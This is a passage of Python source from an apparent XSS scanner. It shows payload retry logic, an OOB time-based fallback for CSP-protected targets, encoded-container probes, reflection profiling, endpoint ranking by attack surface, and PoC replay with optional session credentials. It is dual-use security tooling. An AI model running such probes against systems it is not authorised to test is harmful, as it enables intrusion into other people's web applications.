        # Retry with the concat stamp.  Bounded to two requests and only
        # reached when everything above failed, so a target that confirms
        # normally pays nothing.
        concat_marked = verifier.mark(payload, token, style="concat")
        if concat_marked != marked:
            retry: list[tuple[list[str], str]] = [([], concat_marked)]
            for tset, _v in variants[:1]:
                v2 = concat_marked
                for t in tset:
                    v2 = transform.apply(t, v2)
                retry.append((list(tset) + ["concat_stamp"], v2))
            for tset, variant in retry:
                if token not in variant:
                    continue
                probe = self._set_param(params, data, param, variant, is_body)
                try:
                    resp = req.request(method, url, params=probe["params"],
                                       data=probe["data"])
                    self._bump()
                except Exception:
                    continue
                v = verifier.verify_semantic(
                    resp.text, token, response_headers=dict(resp.headers))
                if v["confirmed"] and verifier.payload_survived(resp.text,
                                                                variant):
                    self._record(req, url, method, param, is_body,
                                 "reflected", context, variant, tset, v, resp,
                                 token)
                    return True
        # Phase 22-3: time-based fallback.  When the marker IS reflected
        # (we got here past the early return) but none of the standard
        # payloads confirmed execution, the target may have a strict CSP
        # that blocks alert().  Try resource-fetch payloads that trigger
        # an OOB callback -- if the browser fetches the callback resource,
        # we know the payload was parsed as HTML despite CSP.
        if self.oob and self._advanced_layers:
            try:
                from . import time_xss as tx_mod
                tx_mod.scan_time_based(
                    self, req, url, method, params, data, param, is_body)
                # Phase 176u: record AFTER the layer has actually run.  The
                # touch_layer used to sit before the call, so a failure on
                # entry -- a bad import, a renamed symbol -- still printed
                # "L7_time_based: ran" in the client's coverage matrix while
                # the CSP fallback had done nothing at all.  Same lie, same
                # fix as L6_dom_dynamic (scanner_layers.py:93-105), which is
                # the pattern copied here including the failed-status row.
                self.coverage.touch_layer(
                    url, "L7_time_based", method,
                    detail=f"fallback for param '{param}' (CSP may block alert)")
            except Exception as e:
                self.coverage.record_layer(url, "L7_time_based", method,
                                           status="failed",
                                           detail=f"{type(e).__name__}: "
                                                  f"{str(e)[:140]}")
                _log.warning("L7_time_based failed for %s (%s: %s); the CSP "
                             "fallback did not run on this parameter", url,
                             type(e).__name__, e)
        return False

    # -- L4 stored XSS -----------------------------------------------------

    def _is_marker_escaped(self, text: str, marker: str) -> bool:
        """Phase 27-1: detect whether the marker is HTML-encoded in the response.

        When the server applies context-aware output encoding, the marker
        (a plain alphanumeric token like ``xss9a3f``) will appear in the
        response but any ``<``/``>``/``"`` characters around it will be
        encoded as ``&lt;``/``&gt;``/``&quot;``.  We detect this by
        checking whether the marker appears inside an escaped context:
        if the character immediately before or after the marker (in the
        raw response) is part of an HTML entity (``&...;``), the server
        is encoding the surrounding input.

        Returns True if the marker appears to be inside an escaped
        context (early-stop is safe), False otherwise.
        """

        # Phase 93: delegates to the canonical implementation in
        # context.py -- do not re-implement it here.
        return ctx.is_marker_escaped(text, marker)

    def _try_pre_encoded(self, req, url, method, params, data, param,
                         is_body, orig_value, struct, context):
        """Phase 34: fire container-encoded probes (base64/JWT/JSON).

        The base payload is token-marked FIRST, then re-wrapped into the
        container the original value used -- so the app decodes it back to
        the executable payload and the semantic verifier can confirm it.
        No transform chains: the container encoding IS the transformation.
        """
        self.coverage.touch_layer(
            url, "L1_pre_encoded", method,
            detail=f"param='{param}' struct={struct}")
        for base in pre_mod.PRE_ENCODE_BASES:
            token = "xssv_" + secrets.token_hex(4)
            marked = verifier.mark(base, token)
            enc = pre_mod.encode_payload(orig_value, struct, marked)
            if not enc:
                continue
            probe = self._set_param(params, data, param, enc, is_body)
            try:
                resp2 = req.request(method, url, params=probe["params"],
                                    data=probe["data"])
                self._bump()
                self.coverage.record_request(url, method)
            except Exception:
                continue
            w = wafmod.detect(resp2)
            if w.get("blocked") and w.get("reason"):
                continue
            v = verifier.verify_semantic(resp2.text, token,
                                         response_headers=dict(resp2.headers))
            if v["confirmed"]:
                _cls, _conf, _det = _grade_evidence(
                    None, "high",
                    v["detail"] + f" (pre-encoded {struct} param)")
                self._add(Finding(**{
                    "url": url, "method": method, "param": param,
                    "type": "reflected", "context": context,
                    "payload": enc,
                    "transform": [f"pre_encode:{struct}"],
                    "severity": "high",
                    "confidence": _conf,
                    "detail": _det,
                    "evidence_class": _cls,
                    "headless": None,
                    "proof": _proof(resp2, method, param, enc),
                }))
                return True
        return False

    def _probe_reflection_profile(self, req, url, method, params, data,
                                  param, is_body):
        """Phase 31: sandwich-marker probe (DalFox-style).

        Sends ONE extra request whose value is ``<token>"'><>()=/;`` and
        analyzes which special characters survive verbatim / come back
        encoded / are stripped.  Returns a reflection-profile dict, or
        None when the probe itself did not reflect (the caller then keeps
        the default payload/transform order -- prioritization only).
        """
        probe_token = _stem_marker("xssp_") + secrets.token_hex(4)
        probe_val = rp_mod.build_probe(probe_token)
        probe = self._set_param(params, data, param, probe_val, is_body)
        try:
            resp = req.request(method, url, params=probe["params"],
                               data=probe["data"])
            self._bump()
            self.coverage.record_request(url, method)
        except Exception:
            return None
        prof = rp_mod.profile_reflection(resp.text or "", probe_token)
        if prof is None or not prof["reflected"]:
            return None
        self.coverage.touch_layer(url, "L1_reflection_profile", method,
                                  detail=prof["detail"])
        if self.verbose:
            _log.debug(f"    [profile] {prof['detail']}")
        return prof

    @staticmethod
    def _dedupe_endpoint_signatures(endpoints):
        """Phase 32: drop endpoints whose scan signature was already seen.

        Signature = (method, host, path, fragment, sorted param names, sorted
        body field names).  Query VALUES are deliberately excluded: /search?q=1
        and /search?q=2 exercise the same sink, so only the first crawl
        result per signature is scanned.  The FRAGMENT is deliberately
        INCLUDED (Phase 209): for a hash-routing SPA the fragment *is* the
        route -- /#/search and /#/basket are different client-side pages that
        happen to share one server path, and leaving the fragment out of the
        signature collapsed every discovered route into the first one.
        Index 0 (the user entry point) always survives.
        """
        from urllib.parse import urlparse
        seen = set()
        out = []
        for i, (url, method, params, data) in enumerate(endpoints):
            try:
                p = urlparse(url)
                sig = (method.upper(), p.netloc.lower(), p.path or "/",
                       p.fragment or "",
                       tuple(sorted(params or {})),
                       tuple(sorted(data or {})))
            except Exception:
                sig = None  # unparseable -> keep as-is
            if i and sig is not None and sig in seen:
                continue
            if sig is not None:
                seen.add(sig)
            out.append((url, method, params, data))
        return out

    @staticmethod
    def _audit_priority(endpoints):
        """Phase 33: rank endpoints by attack-surface value (Burp's 80/20
        audit ordering).  More parameters first, POST before GET, and
        interesting path keywords (admin/comment/profile/...) boosted.
        Stable sort: equal-value endpoints keep their crawl order."""
        _KEYS = ("admin", "comment", "profile", "search", "upload",
                 "message", "config", "user", "settings", "feedback")

        def _score(ep):
            url, method, params, data = ep
            s = (len(params or {}) + len(data or {})) * 10
            if method.upper() == "POST":
                s += 5
            low = (url or "").lower()
            if any(k in low for k in _KEYS):
                s += 5
            return -s

        return sorted(endpoints, key=_score)


    def _record(self, req, url, method, param, is_body, ftype, context, payload,
                tset, verify, resp, token):
        # Phase 267: a markup reflection in a non-HTML response (JSON,
        # text/plain, ...) cannot execute in a browser tab.  Phase 179 kept
        # it as a low/low finding, but every severity-agnostic consumer
        # (XSSMaze benchmark URL extraction, SARIF, JSON API users) still
        # treated it as a live hit -- 4 of the 5 remaining control FPs in
        # the 2026-12-25 real run were exactly this.  Do not emit it.
        try:
            _ctype = (resp.headers.get("Content-Type") or "").lower() if resp is not None else ""
        except Exception:
            _ctype = ""
        if _ctype and not any(t in _ctype for t in (
                "text/html", "application/xhtml", "image/svg",
                "text/xml", "application/xml")):
            # Phase 267: JSONP/script responses (application/javascript) are
            # executable when included via <script src>; allow only findings
            # the verifier explicitly confirmed as js_response, not generic
            # HTML-markup reflections in a non-HTML body.
            _vctx = verify.get("context") if isinstance(verify, dict) else None
            if not ((context == "js_response" or _vctx == "js_response")
                    and ("javascript" in _ctype or "ecmascript" in _ctype)):
                _log.debug("suppressed reflected finding on non-HTML content-type %s",
                           _ctype.split(";")[0].strip())
                return
        headless = None
        if self.use_headless:
            if is_body and self.json_body is not None:
                # Phase 46: headless confirmation replays the probe as a
                # form body -- meaningless for JSON-carrier findings (the
                # semantic confirmation already ran against the real JSON
                # response), so skip rather than confirm against the wrong
                # content type.
                headless = {"available": False, "confirmed": False,
                            "detail": "json carrier; headless replay skipped"}
            else:
                # Phase 261: `(key:search)` findings carry the payload in
                # the parameter NAME; a value-slot replay would send a key
                # literally named "(key:search)" and could never confirm.
                _hp_param, _hp_payload = param, payload
                if (isinstance(param, str) and param.startswith("(key:")
                        and param.endswith(")")):
                    _hp_param, _hp_payload = payload, "1"
                headless = verifier.verify_headless(
                    url, method,
                    params=None if is_body else {_hp_param: _hp_payload},
                    data={_hp_param: _hp_payload} if is_body else None,
                    headers=dict(self.req.session.headers),
                    token=token,
                    auth_local_storage=self.auth_local_storage)
        severity, confidence = "high", "high"
        detail = verify["detail"]
        # Phase 32: content-type confidence downgrade (ZAP-style).  Markup
        # reflected into a JSON/plain-text response cannot execute in a
        # browser tab -- keep the finding (the reflection is real) but mark
        # it low-confidence so humans prioritize real HTML sinks first.
        try:
            ctype = (resp.headers.get("Content-Type") or "").lower() if resp is not None else ""
        except Exception:
            ctype = ""
        if ctype and not any(t in ctype for t in (
                "text/html", "application/xhtml", "image/svg",
                "text/xml", "application/xml")):
            # Phase 179 (user decision): severity drops WITH confidence.
            # A reflection in a non-HTML response cannot execute in a
            # browser tab; carrying it at high severity meant every
            # severity-only consumer (benchmark FP gate, SARIF error
            # level, report highlighting) treated it like a live sink.
            # The finding is kept -- severity AND confidence read low.
            confidence = "low"
            severity = "low"
            detail = (detail + " (non-HTML content-type '%s')"
                      % ctype.split(";")[0].strip())
        evidence, confidence, detail = _grade_evidence(headless, confidence,
                                                      detail)
        # Phase 188: kxss-style meta-char triage, when this param was
        # sandwich-probed.  Metadata only -- the profile never confirms or
        # denies anything, it just tells the report reader which characters
        # the server leaves RAW.  Attached AFTER the literal-keyed Finding
        # construction: an evidence-coverage gate pins every Finding(**var)
        # pass-through site, and this is not a pass-through.
        _prof = getattr(self, "_reflection_profiles", {}).get((url, param))
        _meta = rp_mod.triage_line(_prof)
        finding = Finding(**{
            "url": url, "method": method, "param": param,
            "type": ftype, "context": context, "payload": payload,
            "transform": tset, "severity": severity,
            "confidence": confidence, "detail": detail,
            # The strongest evidence class actually behind this finding, stated
            # instead of being implied by a severity label.  Its OWN key: every
            # other producer in this codebase (~50 sites across layers/*,
            # async_scanner, sandbox) writes an evidence EXCERPT into `evidence`,
            # and report.py / report_ai.py read that as descriptive text.  A tier
            # name in there silently replaced the reflected-markup excerpt.
            "evidence_class": evidence,
            # Phase 164: WHERE the payload actually rode.  The PoC generator
            # used to infer this from the method ("POST -> body"), which is
            # wrong for every position-shift finding: _try_position_shift
            # re-fires the parameter into the OTHER location, so a POST whose
            # payload rode the query shipped a curl with the payload in the
            # body -- the one place the WAF inspects.  Measured on
            # pos-pshift-01: the shipped PoC replayed into "Sorry, you have
            # been blocked", while the query carrier returns 200 and reflects.
            "param_in": "body" if is_body else "query",
            "headless": headless, "proof": _proof(resp, method, param, payload),
        })
        if _meta:
            finding.data["reflected_meta"] = _meta
        self._add(finding)

    def _maybe_headless_verify(self, finding: Finding) -> None:
        """Phase 217: headless-confirm findings that bypassed ``_record``.

        The async engine confirms EVERY finding through its scan()-level
        wrapper (Phase 183); sync only confirmed ``_record`` findings, so
        the L8 request carriers (header / path / cookie / error) -- which
        are ``_add``ed directly -- never got browser evidence even under
        ``--headless`` (measured 2026-10-11, same target both engines:
        sync path_xss = browser-unavailable/no-proof while async's =
        browser-executed).  That asymmetry is also the prerequisite the
        1.5-② severity cap is waiting on: capping "no browser evidence +
        no proof" highs while the confirmation paths differed would have
        broken engine severity parity.

        Guards mirror the async wrapper (``_headless_verify_finding``)
        verbatim: already-carries-browser-evidence / OOB callback /
        placeholder payload / unattributable token / replay dedup.  The
        token-unattributable guard is what keeps the STATIC hints out --
        their payload is a code snippet, not a runnable replay.  Re-grades
        through the SAME ``_grade_evidence``.  Never raises: a failed
        verification degrades to ``errored`` like ``_record``'s does.
        """
        d = finding.data
        if d.get("headless") is not None:
            return
        if d.get("evidence_class") == EVIDENCE_OOB:
            return
        url = d.get("url")
        if not url:
            return
        payload = d.get("payload") or ""
        if payload.startswith("(") and payload.endswith(")"):
            return
        token = extract_replay_token(payload)
        if not token:
            return
        is_body = d.get("param_in") == "body"
        if is_body and getattr(self, "json_body", None) is not None:
            return
        seen = getattr(self, "_hverify_seen", None)
        if seen is None:
            seen = set()
            self._hverify_seen = seen
        key = (url, d.get("param"), payload)
        if key in seen:
            return
        seen.add(key)
        try:
            result = verifier.verify_headless(
                url, d.get("method") or "GET",
                params=None if is_body else {d.get("param") or "": payload},
                data={d.get("param") or "": payload} if is_body else None,
                headers=dict(self.req.session.headers),
                token=token,
                auth_local_storage=self.auth_local_storage)
        except Exception as e:
            _log.warning("headless verification failed for %s: %s",
                         url, e, exc_info=self.verbose)
            result = {"available": False, "confirmed": False,
                      "outcome": "errored",
                      "detail": f"sync headless verify error: {e}"}
        _cls, _conf, _det = _grade_evidence(
            result, d.get("confidence"), d.get("detail") or "")
        d["headless"] = result
        d["evidence_class"] = _cls
        d["confidence"] = _conf
        d["detail"] = _det

    def _add(self, finding: Finding):
        # Phase 48: see findings.attach_replay_ctx -- carries the CSRF /
        # hidden fields of the original request onto confirmed findings.
        try:
            from .findings import attach_replay_ctx
            attach_replay_ctx(finding, getattr(self, "_tl", None))
        except Exception:
            pass
        # Phase 217: browser-confirm bypass findings when --headless is on
        # (see _maybe_headless_verify).  Runs BEFORE the append so the
        # progress consumer never sees an unconfirmed shape the async
        # engine would have confirmed.
        if getattr(self, "use_headless", False):
            self._maybe_headless_verify(finding)
        # Phase 218: the evidence-shape severity cap (1.5-②) -- after the
        # mirror so a just-confirmed finding keeps its high shelf.
        cap_unverified_severity(finding.data)
        with self._lock:
            self.findings.append(finding)
        if self._progress:
            self._progress.on_finding(finding.data)

    def _check_cancel(self):
        """Abort cooperatively when the operator cancelled the scan.

        Raises BudgetExhausted, which the API worker maps to CANCELLED
        (with the findings gathered so far) when the flag is set.
        """
        # getattr, not self.cancel_event: test helpers build Scanner via
        # __new__ and set attributes by hand -- a bare instance must skip
        # cancellation, not crash on the missing attribute.
        ev = getattr(self, "cancel_event", None)
        if ev is not None and ev.is_set():
            raise BudgetExhausted("scan cancelled by operator")

    def _bump(self):
        with self._lock:
            self.requests_made += 1
        if self._progress:
            self._progress.on_request()

    # -- dedup + poc ---------------------------------------------------------
    @staticmethod
    def _dedup_key(d: dict) -> tuple:
        """Group key for collapsing duplicate findings.  Two findings are the
        same issue when they hit the same sink with the same parameter on the
        same (normalized) URL and context -- regardless of which crawl path or
        transform variant discovered them.

        For DOM types we strip the query string: a DOM XSS reachable via
        location.hash / document.cookie is independent of URL query params, so
        ``/dom`` and ``/dom?probe=1`` are the same finding and must merge.
        """
        url = _norm(d.get("url") or "")
        if d.get("type") in ("dom", "dom_dynamic"):
            url = url.split("?", 1)[0]
            # Phase 213: the delivered key (``q`` / ``q@hash``) does not split
            # groups either -- the same sink on the same page is one issue no
            # matter which taint source carried the marker, and the remediation
            # is the sink.  Keying on param would turn "search AND hash both
            # reach innerHTML" into two findings where there was one.
            return (d.get("type"), url, None, d.get("context"))
        return (d.get("type"), url, d.get("param"), d.get("context"))

    def dedup(self):
        """Collapse duplicate findings, keeping the highest-severity copy of
        each (type, url, param, context) group.  Idempotent."""
        if not self.findings:
            return
        groups: dict = {}
        order: list = []
        for f in self.findings:
            k = self._dedup_key(f.data)
            if k not in groups:
                groups[k] = f
                order.append(k)
            else:
                # keep the higher-severity finding; tie-break: already kept.
                sev = SEVERITY_ORDER.get(f.data.get("severity"), 0)
                cur = SEVERITY_ORDER.get(groups[k].data.get("severity"), 0)
                if sev > cur:
                    groups[k] = f
        self.findings = [groups[k] for k in order]

    def attach_pocs(self):
        """Generate a reproducible PoC for every finding (curl / URL / HTML).

        Also enriches each finding with a CVSS v3.1 score and a replay
        command (curl/browser URL/HTML PoC).  Call once after scanning +
        dedup, before building reports.
        """
        for f in self.findings:
            try:
                cookies = None
                replay_headers = None
                if getattr(self, "poc_include_auth", False):
                    try:
                        cookies = self.req.session.cookies.get_dict() or None
                    except Exception:
                        cookies = None
                    # Phase 98: replay-worthy session headers too
                    # (Authorization / X-API-Key / custom anti-bot ...).
                    # Cookie is carried by the -b channel, transport
                    # control headers are dropped inside build_poc.
                    try:
                        replay_headers = (dict(self.req.session.headers)
                                          or None)
                    except Exception:
                        replay_headers = None
                f.data["poc"] = pocmod.build_poc(
                    f, csrf_fields=f.data.get("csrf_fields"),
                    cookies=cookies, headers=replay_headers)
            except Exception as e:
                if self.verbose:
                    _log.debug(f"    [!] PoC build error: {e}")
                f.data["poc"] = {"curl": "", "url": "", "html": ""}
            # CVSS v3.1 scoring (Phase 6).
            try:
                enriched = cvss_mod.enrich_finding(f.data)
                f.data["cvss_score"] = enriched["cvss_score"]
                f.data["cvss_severity"] = enriched["cvss_severity"]
                f.data["cvss_vector"] = enriched["cvss_vector"]
            except Exception as e:
                if self.verbose:
                    _log.debug(f"    [!] CVSS score error: {e}")
                f.data.setdefault("cvss_score", 0.0)
                f.data.setdefault("cvss_severity", "info")
                f.data.setdefault("cvss_vector", "")
            # Replay PoC (curl/browser/HTML).
            try:
                replay = replay_mod.replay_for_finding(f.data, cookies=cookies)
                f.data["replay"] = replay
            except Exception as e:
                if self.verbose:
                    _log.debug(f"    [!] replay build error: {e}")
                f.data["replay"] = {}
            # Phase 135: actually RUN the PoC once.  Everything above only
            # *builds* strings -- nothing checked that the exported curl /
            # URL / HTML reproduces the finding, so "reproducible PoC" was a
            # claim rather than a measurement.  One request per finding
            # (findings are rare); disable with --no-poc-verify.
            if getattr(self, "_poc_verify", False) and self.req is not None:
                try:
                    # Counting proxy: the replayer drives the Requester
                    # directly and never bumps, so without this its requests
                    # would not appear in the scan's total.
                    verdict = verifyfix_mod.verify_poc(
                        CountingRequester(self.req, self._bump), f.data,
                        verbose=self.verbose)
                    if (not getattr(self, "poc_include_auth", False)
                            and verdict.get("verified")):
                        # The replay used the scan session; the exported PoC
                        # does not carry it.  Say so, rather than letting a
                        # reader discover it as a 401.
                        try:
                            _creds = bool(
                                self.req.session.cookies.get_dict()
                                or self.req.session.headers)
                        except Exception:
                            _creds = False
                        if _creds:
                            verdict["note"] = (
                                "replayed with the scan session; the exported "
                                "PoC omits credentials (pass "
                                "--poc-include-auth to include them)")
                    f.data["poc_verified"] = verdict.get("verified")
                    f.data["poc_verify"] = verdict
                except Exception as e:
                    if self.verbose:
                        _log.debug(f"    [!] PoC verify error: {e}")
                    f.data.setdefault("poc_verified", None)

    # -- L7 advanced detection layers (Phase 1+) ---------------------------

